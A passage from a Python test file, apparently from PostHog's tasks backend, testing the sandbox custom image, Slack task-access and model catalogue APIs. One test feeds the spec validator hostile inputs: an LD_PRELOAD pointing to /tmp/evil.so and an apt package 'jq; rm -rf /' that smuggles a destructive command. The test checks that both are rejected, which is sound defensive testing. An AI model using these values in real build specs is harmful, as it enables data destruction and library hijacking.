        image = _make_custom_image(team=self.team, user=owner, name="shared")
        client = self._client_for(self.create_organization_user("member"))

        listed = client.get(self.base_url)
        retrieved = client.get(self.detail_url(image.id))

        self.assertEqual([result["id"] for result in listed.json()["results"]], [str(image.id)])
        self.assertEqual(retrieved.status_code, status.HTTP_200_OK)

    def test_rename_other_team_image_returns_404(self):
        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        other_image = _make_custom_image(team=other_team, user=self.user, name="theirs")
        response = self.client.patch(self.detail_url(other_image.id), {"name": "mine"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    def test_rename_disabled_without_vm_sandbox_flag(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        self.enable_vm_sandbox_flag(False)
        response = self.client.patch(self.detail_url(image.id), {"name": "renamed"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)

    def test_rename_empty_body_is_noop_success(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        response = self.client.patch(self.detail_url(image.id), {}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["name"], "img")
        image.refresh_from_db()
        self.assertEqual(image.name, "img")

    def test_rename_returns_404_when_image_deleted_after_update(self):
        # A concurrent delete between the UPDATE and the reload must surface as a
        # 404 (the facade's missing-image contract), not a 500 from DoesNotExist.
        image = _make_custom_image(team=self.team, user=self.user, name="img")

        real_get = tasks_facade.get_sandbox_custom_image

        def get_after_delete(image_id, team_id, user_id):
            # Simulate another request deleting the row right after our UPDATE lands.
            SandboxCustomImage.objects.filter(id=image_id).delete()
            return real_get(image_id, team_id, user_id)

        with patch.object(tasks_facade, "get_sandbox_custom_image", side_effect=get_after_delete):
            response = self.client.patch(self.detail_url(image.id), {"name": "renamed"}, format="json")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @parameterized.expand(
        [
            ("first_spec", {}, [("spec", "created", None, "masked")]),
            (
                "changed_spec",
                {"version": 1, "apt_packages": ["git"], "run_commands": [], "repo_setup_commands": [], "env": {}},
                [("spec", "changed", "masked", "masked")],
            ),
            (
                "same_spec",
                {"version": 1, "apt_packages": ["jq"], "run_commands": [], "repo_setup_commands": [], "env": {}},
                [],
            ),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_build_with_inline_spec_persists_and_triggers_workflow(
        self, _name, initial_spec, expected_changes, mock_workflow
    ):
        image = _make_custom_image(team=self.team, user=self.user, name="img", spec=initial_spec)
        response = self.client.post(
            self.detail_url(image.id) + "build/",
            {"spec_yaml": "version: 1\napt_packages: [jq]\n"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["status"], "scanning")
        image.refresh_from_db()
        self.assertEqual(image.spec["apt_packages"], ["jq"])
        mock_workflow.assert_called_once_with(str(image.id), self.team.id)
        logged_changes = []
        for log in ActivityLog.objects.filter(
            scope="SandboxCustomImage", item_id=str(image.id), activity="updated", user=self.user
        ):
            assert log.detail is not None
            logged_changes += [
                (change["field"], change["action"], change["before"], change["after"])
                for change in log.detail["changes"]
            ]
        self.assertEqual(logged_changes, expected_changes)

    @parameterized.expand(
        [
            ("shared", False, ["created", "updated", "updated", "deleted"]),
            ("private", True, []),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_image_activity_skips_private_images(self, _name, private, expected_activities, _mock_workflow):
        image = _make_custom_image(team=self.team, user=self.user, name="img", private=private)
        response = self.client.patch(self.detail_url(image.id), {"description": "fresh"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        response = self.client.post(
            self.detail_url(image.id) + "build/",
            {"spec_yaml": "version: 1\napt_packages: [jq]\n"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(self.client.delete(self.detail_url(image.id)).status_code, status.HTTP_204_NO_CONTENT)

        self.assertEqual(
            list(
                ActivityLog.objects.filter(scope="SandboxCustomImage", item_id=str(image.id))
                .order_by("created_at")
                .values_list("activity", flat=True)
            ),
            expected_activities,
        )

    @parameterized.expand(
        [
            ("invalid_yaml", "version: [unclosed"),
            ("not_a_mapping", "- just\n- a\n- list\n"),
            ("unsupported_version", "version: 2\napt_packages: [jq]\n"),
            ("blocked_env_key", "version: 1\nenv:\n  LD_PRELOAD: /tmp/evil.so\n"),
            ("bad_apt_package", "version: 1\napt_packages: ['jq; rm -rf /']\n"),
            ("empty_spec", "version: 1\n"),
            ("repo_setup_without_repository", "version: 1\nrepo_setup_commands: ['uv sync']\n"),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_build_rejects_invalid_specs(self, _name, spec_yaml, mock_workflow):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        response = self.client.post(self.detail_url(image.id) + "build/", {"spec_yaml": spec_yaml}, format="json")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_workflow.assert_not_called()
        image.refresh_from_db()
        self.assertEqual(image.status, SandboxCustomImage.Status.DRAFT)

    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_build_rejected_while_in_progress(self, mock_workflow):
        image = _make_custom_image(
            team=self.team, user=self.user, name="img", status=SandboxCustomImage.Status.BUILDING
        )
        response = self.client.post(
            self.detail_url(image.id) + "build/", {"spec_yaml": "version: 1\napt_packages: [jq]\n"}, format="json"
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_workflow.assert_not_called()

    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    @patch("products.tasks.backend.logic.services.image_spec.validate_spec_buildable")
    def test_build_rejected_when_refresh_claims_image_after_initial_read(self, mock_validate, mock_workflow):
        image = _make_custom_image(
            team=self.team,
            user=self.user,
            name="img",
            status=SandboxCustomImage.Status.READY,
            spec={"version": 1, "apt_packages": ["git"]},
        )

        mock_validate.side_effect = lambda *_args: (
            SandboxCustomImage.objects.for_team(self.team.id)
            .filter(id=image.id, status=SandboxCustomImage.Status.READY)
            .update(status=SandboxCustomImage.Status.BUILDING)
        )

        response = self.client.post(
            self.detail_url(image.id) + "build/", {"spec_yaml": "version: 1\napt_packages: [jq]\n"}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        mock_workflow.assert_not_called()
        image.refresh_from_db()
        self.assertEqual(image.status, SandboxCustomImage.Status.BUILDING)
        self.assertEqual(image.spec["apt_packages"], ["git"])

    def test_other_team_image_not_reachable(self):
        other_org = Organization.objects.create(name="Other Org")
        other_team = Team.objects.create(organization=other_org, name="Other Team")
        other_image = _make_custom_image(team=other_team, user=self.user, name="theirs")

        self.assertEqual(self.client.get(self.detail_url(other_image.id)).status_code, status.HTTP_404_NOT_FOUND)

        response = self.client.post(
            "/api/projects/@current/sandbox_environments/",
            {"name": "Env", "network_access_level": "full", "custom_image_id": str(other_image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_environment_carries_custom_image_fields(self):
        image = _make_custom_image(
            team=self.team,
            user=self.user,
            name="ready-img",
            status=SandboxCustomImage.Status.READY,
            modal_image_name="posthog-sandbox-custom-1-abc:v1",
        )
        response = self.client.post(
            "/api/projects/@current/sandbox_environments/",
            {"name": "Env", "network_access_level": "full", "custom_image_id": str(image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["custom_image_id"], str(image.id))
        self.assertEqual(data["custom_image_name"], "ready-img")
        self.assertEqual(data["custom_image_status"], "ready")

        env_id = data["id"]
        response = self.client.patch(
            f"/api/projects/@current/sandbox_environments/{env_id}/", {"custom_image_id": None}, format="json"
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIsNone(response.json()["custom_image_id"])

    def test_delete_image_clears_environment_reference(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        env = SandboxEnvironment.objects.create(team=self.team, name="Env", created_by=self.user, custom_image=image)

        response = self.client.delete(self.detail_url(image.id))
        self.assertEqual(response.status_code, status.HTTP_204_NO_CONTENT)
        env.refresh_from_db()
        self.assertIsNone(env.custom_image_id)
        self.assertTrue(
            ActivityLog.objects.filter(scope="SandboxCustomImage", item_id=str(image.id), activity="deleted").exists()
        )

    def test_endpoints_forbidden_when_vm_flag_disabled(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        self.enable_vm_sandbox_flag(False)

        self.assertEqual(self.client.get(self.base_url).status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(
            self.client.post(self.base_url, {"name": "Blocked"}, format="json").status_code,
            status.HTTP_403_FORBIDDEN,
        )
        self.assertEqual(
            self.client.post(
                self.detail_url(image.id) + "build/", {"spec_yaml": "version: 1\napt_packages: [jq]\n"}, format="json"
            ).status_code,
            status.HTTP_403_FORBIDDEN,
        )
        response = self.client.post(
            "/api/projects/@current/sandbox_environments/",
            {"name": "Env", "network_access_level": "full", "custom_image_id": str(image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_endpoints_forbidden_without_origin_payload(self):
        with patch("posthoganalytics.get_feature_flag_payload", return_value=None):
            self.assertEqual(self.client.get(self.base_url).status_code, status.HTTP_403_FORBIDDEN)

    def test_create_with_repository_seeds_builder(self):
        response = self.client.post(
            self.base_url,
            {"name": "Repo image", "repository": "posthog/hedgebox"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["repository"], "posthog/hedgebox")
        task = Task.objects.get(id=data["builder_task_id"])
        self.assertEqual(task.repository, "posthog/hedgebox")
        self.assertEqual(task.origin_product, Task.OriginProduct.IMAGE_BUILDER)
        self.assertEqual(task.profile, "image_builder")
        run = task.runs.order_by("-created_at").first()
        assert run is not None
        self.assertIn("/tmp/workspace/repos/posthog/hedgebox", run.state["pending_user_message"])

    def test_team_and_user_caps_enforced(self):
        _make_custom_image(team=self.team, user=self.user, name="existing")
        with patch("products.tasks.backend.facade.api.MAX_CUSTOM_IMAGES_PER_TEAM", 1):
            response = self.client.post(self.base_url, {"name": "Over team cap"}, format="json")
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertIn("team already has", response.json()["detail"])
        with patch("products.tasks.backend.facade.api.MAX_CUSTOM_IMAGES_PER_USER", 1):
            response = self.client.post(self.base_url, {"name": "Over user cap"}, format="json")
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertIn("You already have", response.json()["detail"])

    def test_private_image_hidden_from_other_team_members(self):
        other_user = self.create_organization_user("imageowner")
        private_image = _make_custom_image(
            team=self.team,
            user=other_user,
            name="their-private",
            private=True,
            status=SandboxCustomImage.Status.READY,
            modal_image_name="posthog-sandbox-custom-x:latest",
        )

        names = [i["name"] for i in self.client.get(self.base_url).json()["results"]]
        self.assertNotIn("their-private", names)
        self.assertEqual(self.client.get(self.detail_url(private_image.id)).status_code, status.HTTP_404_NOT_FOUND)

        response = self.client.post(
            "/api/projects/@current/sandbox_environments/",
            {"name": "Env", "network_access_level": "full", "custom_image_id": str(private_image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_private_image_visible_to_creator(self):
        mine = _make_custom_image(team=self.team, user=self.user, name="my-private", private=True)
        names = [i["name"] for i in self.client.get(self.base_url).json()["results"]]
        self.assertIn("my-private", names)
        self.assertEqual(self.client.get(self.detail_url(mine.id)).status_code, status.HTTP_200_OK)

    def test_builder_task_action_reseeds_after_terminal_run(self):
        create_response = self.client.post(self.base_url, {"name": "Reseed me"}, format="json")
        image_id = create_response.json()["id"]
        original_task_id = create_response.json()["builder_task_id"]

        image = SandboxCustomImage.objects.unscoped().get(id=image_id)
        image.spec = {"version": 1, "apt_packages": ["jq"], "run_commands": [], "env": {}}
        image.version = 1
        image.save()
        TaskRun.objects.filter(task_id=original_task_id).update(status=TaskRun.Status.COMPLETED)

        response = self.client.post(self.detail_url(image_id) + "builder_task/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        new_task_id = response.json()["builder_task_id"]
        self.assertNotEqual(new_task_id, original_task_id)

        run = Task.objects.get(id=new_task_id).runs.order_by("-created_at").first()
        assert run is not None
        message = run.state["pending_user_message"]
        self.assertIn("EXISTING SPEC", message)
        self.assertIn("apt_packages", message)

    @parameterized.expand([("live", False), ("finished", True)])
    def test_builder_task_action_gives_each_editor_their_own_session(self, _name, creator_session_finished):
        creator = self.create_organization_user("imageowner")
        creator_client = self._client_for(creator)
        create_response = creator_client.post(self.base_url, {"name": "Shared"}, format="json")
        image_id = create_response.json()["id"]
        creator_task_id = create_response.json()["builder_task_id"]

        admin_task_id = self.client.post(self.detail_url(image_id) + "builder_task/").json()["builder_task_id"]
        self.assertNotEqual(admin_task_id, creator_task_id)
        self.assertEqual(Task.objects.get(id=admin_task_id).created_by_id, self.user.id)
        if creator_session_finished:
            TaskRun.objects.filter(task_id=creator_task_id).update(status=TaskRun.Status.COMPLETED)

        response = creator_client.post(self.detail_url(image_id) + "builder_task/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        reopened_task_id = response.json()["builder_task_id"]
        self.assertEqual(reopened_task_id == creator_task_id, not creator_session_finished)
        self.assertEqual(Task.objects.get(id=reopened_task_id).created_by_id, creator.id)
        self.assertEqual(str(SandboxCustomImage.objects.unscoped().get(id=image_id).builder_task_id), reopened_task_id)
        self.assertEqual(
            Task.objects.filter(team=self.team, origin_product=Task.OriginProduct.IMAGE_BUILDER).count(),
            3 if creator_session_finished else 2,
        )

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_persists_custom_image_id(self, mock_workflow):
        task = self.create_task(created_by=self.user)
        image = _make_custom_image(
            team=self.team,
            user=self.user,
            name="run-img",
            status=SandboxCustomImage.Status.READY,
            modal_image_name="posthog-sandbox-custom-y:latest",
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"custom_image_id": str(image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run_id = response.json()["latest_run"]["id"]
        self.assertEqual(TaskRun.objects.get(id=run_id).state["custom_image_id"], str(image.id))

    @parameterized.expand(
        [
            ("not_ready", {"status": SandboxCustomImage.Status.DRAFT}),
            ("other_users_private", {"private": True, "other_owner": True}),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    def test_run_endpoint_rejects_unusable_custom_image(self, _name, image_kwargs, mock_workflow):
        task = self.create_task(created_by=self.user)
        owner = self.create_organization_user("imgowner") if image_kwargs.pop("other_owner", False) else self.user
        image = _make_custom_image(team=self.team, user=owner, name="bad-img", **image_kwargs)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"custom_image_id": str(image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_bootstrap_run_endpoint_persists_custom_image_id(self):
        task = self.create_task(created_by=self.user)
        image = _make_custom_image(
            team=self.team,
            user=self.user,
            name="bootstrap-img",
            status=SandboxCustomImage.Status.READY,
            modal_image_name="posthog-sandbox-custom-z:latest",
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud", "custom_image_id": str(image.id)},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        run_id = response.json()["id"]
        self.assertEqual(TaskRun.objects.get(id=run_id).state["custom_image_id"], str(image.id))

    def test_build_log_only_in_detail_response(self):
        image = _make_custom_image(
            team=self.team, user=self.user, name="logged", build_log="Step 1/3: apt-get install jq"
        )

        list_item = next(i for i in self.client.get(self.base_url).json()["results"] if i["id"] == str(image.id))
        self.assertEqual(list_item["build_log"], "")

        detail = self.client.get(self.detail_url(image.id)).json()
        self.assertEqual(detail["build_log"], "Step 1/3: apt-get install jq")

    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_build_falls_back_to_stored_spec_when_builder_sandbox_gone(self, mock_workflow):
        create_response = self.client.post(self.base_url, {"name": "Rebuild me"}, format="json")
        image_id = create_response.json()["id"]
        image = SandboxCustomImage.objects.unscoped().get(id=image_id)
        image.spec = {"version": 1, "apt_packages": ["jq"], "run_commands": [], "env": {}}
        image.status = SandboxCustomImage.Status.READY
        image.save()
        assert image.builder_task_id is not None
        TaskRun.objects.filter(task_id=image.builder_task_id).update(status=TaskRun.Status.COMPLETED)

        response = self.client.post(self.detail_url(image_id) + "build/", {}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["status"], "scanning")
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("own_session", True, ["jq"], ["curl"]),
            ("other_member_session_with_stored_spec", False, ["jq"], ["jq"]),
            ("other_member_session_without_stored_spec", False, None, None),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    @patch("products.tasks.backend.logic.services.sandbox.get_sandbox_class_for_sandbox_id")
    def test_build_without_spec_reads_only_the_callers_builder_sandbox(
        self, _name, own_session, stored_packages, built_packages, mock_sandbox_class, mock_workflow
    ):
        create_response = self.client.post(self.base_url, {"name": "Build me"}, format="json")
        image = SandboxCustomImage.objects.unscoped().get(id=create_response.json()["id"])
        if stored_packages is not None:
            image.spec = {"version": 1, "apt_packages": stored_packages, "run_commands": [], "env": {}}
            image.save()
        assert image.builder_task_id is not None
        TaskRun.objects.filter(task_id=image.builder_task_id).update(state={"sandbox_id": "sb-builder"})
        if not own_session:
            Task.objects.filter(id=image.builder_task_id).update(created_by=self.create_organization_user("member"))
        sandbox = mock_sandbox_class.return_value.get_by_id.return_value
        sandbox.execute.return_value = MagicMock(exit_code=0, stdout="version: 1\napt_packages: [curl]\n")

        response = self.client.post(self.detail_url(image.id) + "build/", {}, format="json")

        self.assertEqual(sandbox.execute.called, own_session)
        image = SandboxCustomImage.objects.unscoped().get(id=image.id)
        if built_packages is None:
            self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
            self.assertEqual(response.json()["detail"], "Open the image builder for this image, then build again")
            mock_workflow.assert_not_called()
            self.assertEqual((image.status, image.spec), ("draft", {}))
            return
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual((image.status, image.spec["apt_packages"]), ("scanning", built_packages))
        mock_workflow.assert_called_once()


class TestTaskRunSlackTaskApiAccess(BaseTaskAPITest):
    def _create_run(
        self,
        *,
        origin_product: Task.OriginProduct,
        artifacts: list[dict] | None = None,
        conversation_type: str | None = None,
        with_mapping: bool = False,
    ) -> tuple[Task, TaskRun]:
        creator = self.create_organization_user("thread-starter")
        task = Task.objects.create(
            team=self.team,
            created_by=creator,
            title="Thread task",
            description="Test Description",
            origin_product=origin_product,
        )
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            environment=TaskRun.Environment.CLOUD,
            artifacts=artifacts or [],
        )
        if with_mapping:
            integration = Integration.objects.create(team=self.team, kind="slack", integration_id="T_SLACK", config={})
            SlackThreadTaskMapping.objects.create(
                team=self.team,
                integration=integration,
                slack_workspace_id="T_SLACK",
                channel="D123" if conversation_type == "im" else "C123",
                thread_ts="1234.5678",
                task=task,
                task_run=run,
                mentioning_slack_user_id="U123",
                conversation_type=conversation_type,
            )
        return task, run

    @parameterized.expand(
        [
            ("teammate_cannot_patch_slack_run", Task.OriginProduct.SLACK, "patch", status.HTTP_404_NOT_FOUND),
            ("teammate_can_retrieve_slack_run", Task.OriginProduct.SLACK, "get", status.HTTP_200_OK),
            (
                "teammate_cannot_patch_user_created_run",
                Task.OriginProduct.USER_CREATED,
                "patch",
                status.HTTP_404_NOT_FOUND,
            ),
            (
                "teammate_cannot_retrieve_user_created_run",
                Task.OriginProduct.USER_CREATED,
                "get",
                status.HTTP_404_NOT_FOUND,
            ),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_non_creator_run_access_by_origin(
        self,
        _case_name: str,
        origin_product: Task.OriginProduct,
        method: str,
        expected_status: int,
        _mock_publish_stream_state_event: MagicMock,
    ) -> None:
        task, run = self._create_run(
            origin_product=origin_product,
            conversation_type="public_channel",
            with_mapping=origin_product == Task.OriginProduct.SLACK,
        )

        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/"
        if method == "patch":
            response = self.client.patch(url, {"output": {"marker": "from-teammate"}}, format="json")
        else:
            response = self.client.get(url)

        self.assertEqual(response.status_code, expected_status)

    # The agent posts artifact links into the Slack thread, so everyone reading the thread
    # follows them — not just whoever opened it. Separate from the run-retrieve case above
    # because this also pins `artifacts_download_by_id` into `_READ_ONLY_ACTIONS`: drop it
    # from that tuple and the gate flips to the creator-only control predicate.
    @parameterized.expand(
        [
            ("slack_run_artifact", Task.OriginProduct.SLACK, status.HTTP_302_FOUND),
            ("user_created_run_artifact", Task.OriginProduct.USER_CREATED, status.HTTP_404_NOT_FOUND),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("posthog.storage.object_storage.get_presigned_url")
    def test_non_creator_artifact_download_by_origin(
        self,
        _case_name: str,
        origin_product: Task.OriginProduct,
        expected_status: int,
        mock_presign: MagicMock,
        _mock_publish_stream_state_event: MagicMock,
    ) -> None:
        mock_presign.return_value = "https://example.com/artifact?sig=123"
        artifact_id = uuid.uuid4().hex
        task, run = self._create_run(
            origin_product=origin_product,
            conversation_type="public_channel",
            with_mapping=origin_product == Task.OriginProduct.SLACK,
            artifacts=[
                {
                    "id": artifact_id,
                    "name": "screenshot.png",
                    "type": "output",
                    "content_type": "image/png",
                    "storage_path": "tasks/artifacts/team_1/task_2/run_3/screenshot.png",
                }
            ],
        )

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/{artifact_id}/download/"
        )

        self.assertEqual(response.status_code, expected_status)

    # Only a public channel is open to every member of the workspace, so only its task is
    # widened. A private channel, a group DM and a DM have a closed membership, and an
    # unclassified thread (NULL or UNKNOWN) may be any of them, so those stay with the creator.
    @parameterized.expand(
        [
            ("dm_thread_hidden", "im", status.HTTP_404_NOT_FOUND),
            ("public_channel_thread_readable", "public_channel", status.HTTP_200_OK),
            ("private_channel_thread_hidden", "private_channel", status.HTTP_404_NOT_FOUND),
            ("group_dm_thread_hidden", "mpim", status.HTTP_404_NOT_FOUND),
            ("unknown_thread_hidden", "unknown", status.HTTP_404_NOT_FOUND),
            ("unclassified_thread_hidden", None, status.HTTP_404_NOT_FOUND),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_non_creator_run_access_by_conversation_type(
        self,
        _case_name: str,
        conversation_type: str | None,
        expected_status: int,
        _mock_publish_stream_state_event: MagicMock,
    ) -> None:
        task, run = self._create_run(
            origin_product=Task.OriginProduct.SLACK,
            conversation_type=conversation_type,
            with_mapping=True,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, expected_status)

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_non_creator_cannot_read_slack_run_with_a_private_thread(
        self, _mock_publish_stream_state_event: MagicMock
    ) -> None:
        task, run = self._create_run(
            origin_product=Task.OriginProduct.SLACK,
            conversation_type="public_channel",
            with_mapping=True,
        )
        SlackThreadTaskMapping.objects.create(
            team=self.team,
            integration=Integration.objects.get(team=self.team, kind="slack"),
            slack_workspace_id="T_SLACK",
            channel="C456",
            thread_ts="2345.6789",
            task=task,
            task_run=run,
            mentioning_slack_user_id="U123",
            conversation_type="private_channel",
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_non_creator_cannot_patch_shared_slack_run(self, _mock_publish_stream_state_event: MagicMock) -> None:
        task, run = self._create_run(
            origin_product=Task.OriginProduct.SLACK,
            conversation_type="public_channel",
            with_mapping=True,
        )

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"output": {"marker": "from-teammate"}},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    # The task-detail endpoint must widen the same way the run endpoint does. Before this,
    # a channel collaborator could open the run but got 404 on the task, so the shared task
    # looked deleted. Same conversation-type matrix as the run gate.
    @parameterized.expand(
        [
            ("dm_thread_hidden", "im", status.HTTP_404_NOT_FOUND),
            ("public_channel_thread_readable", "public_channel", status.HTTP_200_OK),
            ("private_channel_thread_hidden", "private_channel", status.HTTP_404_NOT_FOUND),
            ("unclassified_thread_hidden", None, status.HTTP_404_NOT_FOUND),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_non_creator_task_detail_access_by_conversation_type(
        self,
        _case_name: str,
        conversation_type: str | None,
        expected_status: int,
        _mock_publish_stream_state_event: MagicMock,
    ) -> None:
        task, _run = self._create_run(
            origin_product=Task.OriginProduct.SLACK,
            conversation_type=conversation_type,
            with_mapping=True,
        )

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")

        self.assertEqual(response.status_code, expected_status)


class TestModelCatalogueAPI(BaseTaskAPITest):
    GATEWAY_MODELS = (
        GatewayModel(
            id="claude-opus-5-5",
            owned_by="anthropic",
            context_window=1_000_000,
            family="claude-opus",
            reasoning_efforts=("low", "medium", "high", "xhigh", "max"),
            api_shapes=("anthropic-messages",),
        ),
        GatewayModel(
            id="moonshotai/kimi-k3.1-pro",
            owned_by="moonshotai",
            context_window=1_048_576,
            family="kimi-pro",
            api_shapes=("anthropic-messages",),
        ),
        GatewayModel(id="titan-express", owned_by="bedrock", context_window=8_000),
    )

    @parameterized.expand([("paid", True), ("free", False)])
    @override_settings(DEBUG=False)
    def test_returns_routable_gateway_models_marked_by_plan(self, plan: str, opus_allowed: bool):
        self.organization.available_product_features = (
            [{"key": AvailableFeature.POSTHOG_CODE_USAGE, "name": "PostHog Code usage"}] if plan == "paid" else []
        )
        self.organization.save()

        with patch(
            "products.tasks.backend.logic.services.model_catalogue.list_gateway_models",
            return_value=self.GATEWAY_MODELS,
        ):
            response = self.client.get("/api/projects/@current/tasks/models/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        models = {m["model"]: m for m in response.json()["models"]}
        # Bedrock has no runtime adapter, so `titan-express` can't be offered.
        self.assertEqual(list(models), ["claude-opus-5-5", "moonshotai/kimi-k3.1-pro"])
        self.assertEqual(models["claude-opus-5-5"]["runtime_adapter"], "claude")
        self.assertEqual(models["claude-opus-5-5"]["display_name"], "Claude Opus 5.5")
        self.assertEqual(models["claude-opus-5-5"]["context_window"], 1_000_000)
        self.assertIn("max", models["claude-opus-5-5"]["supported_efforts"])
        self.assertIs(models["claude-opus-5-5"]["allowed"], opus_allowed)
        self.assertIs(models["moonshotai/kimi-k3.1-pro"]["allowed"], True)

    @parameterized.expand(
        [
            ("viewer_in_the_rollout", True, ["claude-opus-5-5", "moonshotai/kimi-k3.1-pro"]),
            ("viewer_outside_the_rollout", False, ["claude-opus-5-5"]),
        ]
    )
    @override_settings(DEBUG=False)
    def test_lists_a_gated_model_only_for_a_viewer_in_its_rollout(self, _name, in_rollout, expected):
        with (
            patch(
                "products.tasks.backend.logic.services.model_catalogue.list_gateway_models",
                return_value=self.GATEWAY_MODELS,
            ),
            patch(
                "products.tasks.backend.feature_flags.get_required_model_flag",
                side_effect=lambda model: GATED_MODEL_FLAG if model == "moonshotai/kimi-k3.1-pro" else None,
            ),
            patch(
                "products.tasks.backend.feature_flags.posthoganalytics.feature_enabled", return_value=in_rollout
            ) as feature_enabled,
        ):
            response = self.client.get("/api/projects/@current/tasks/models/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([m["model"] for m in response.json()["models"]], expected)
        self.assertEqual(feature_enabled.call_args.args[0], GATED_MODEL_FLAG)
        self.assertEqual(feature_enabled.call_args.kwargs["distinct_id"], self.user.distinct_id)

    @parameterized.expand(
        [
            ("offered_only", "", [("gpt-6.4-sol", True), ("gpt-6.5-sol", True)]),
            (
                "with_unoffered",
                "?include_unoffered=true",
                [("gpt-6.3-sol", False), ("gpt-6.4-sol", True), ("gpt-6.5-sol", True)],
            ),
        ]
    )
    def test_lists_an_older_version_only_when_asked(self, _name, query, expected):
        listing = tuple(
            GatewayModel(
                id=model,
                owned_by="openai",
                context_window=1_050_000,
                family="gpt-sol",
                release_date=release_date,
                api_shapes=("openai-responses",),
            )
            for model, release_date in (
                ("gpt-6.3-sol", "2027-01-10"),
                ("gpt-6.4-sol", "2027-03-01"),
                ("gpt-6.5-sol", "2027-05-01"),
            )
        )
        with serve_gateway_listing(listing):
            response = self.client.get(f"/api/projects/@current/tasks/models/{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([(m["model"], m["offered"]) for m in response.json()["models"]], expected)

    def test_quotes_each_cost_against_the_named_baseline(self):
        listing = (
            GatewayModel(
                id="claude-sonnet-5",
                owned_by="anthropic",
                context_window=1_000_000,
                name="Claude Sonnet 5",
                family="claude-sonnet",
                input_per_mtok=2.0,
                output_per_mtok=10.0,
                api_shapes=("anthropic-messages",),
            ),
            GatewayModel(
                id="claude-opus-5-5",
                owned_by="anthropic",
                context_window=1_000_000,
                family="claude-opus",
                input_per_mtok=4.0,
                output_per_mtok=20.0,
                api_shapes=("anthropic-messages",),
            ),
            GatewayModel(
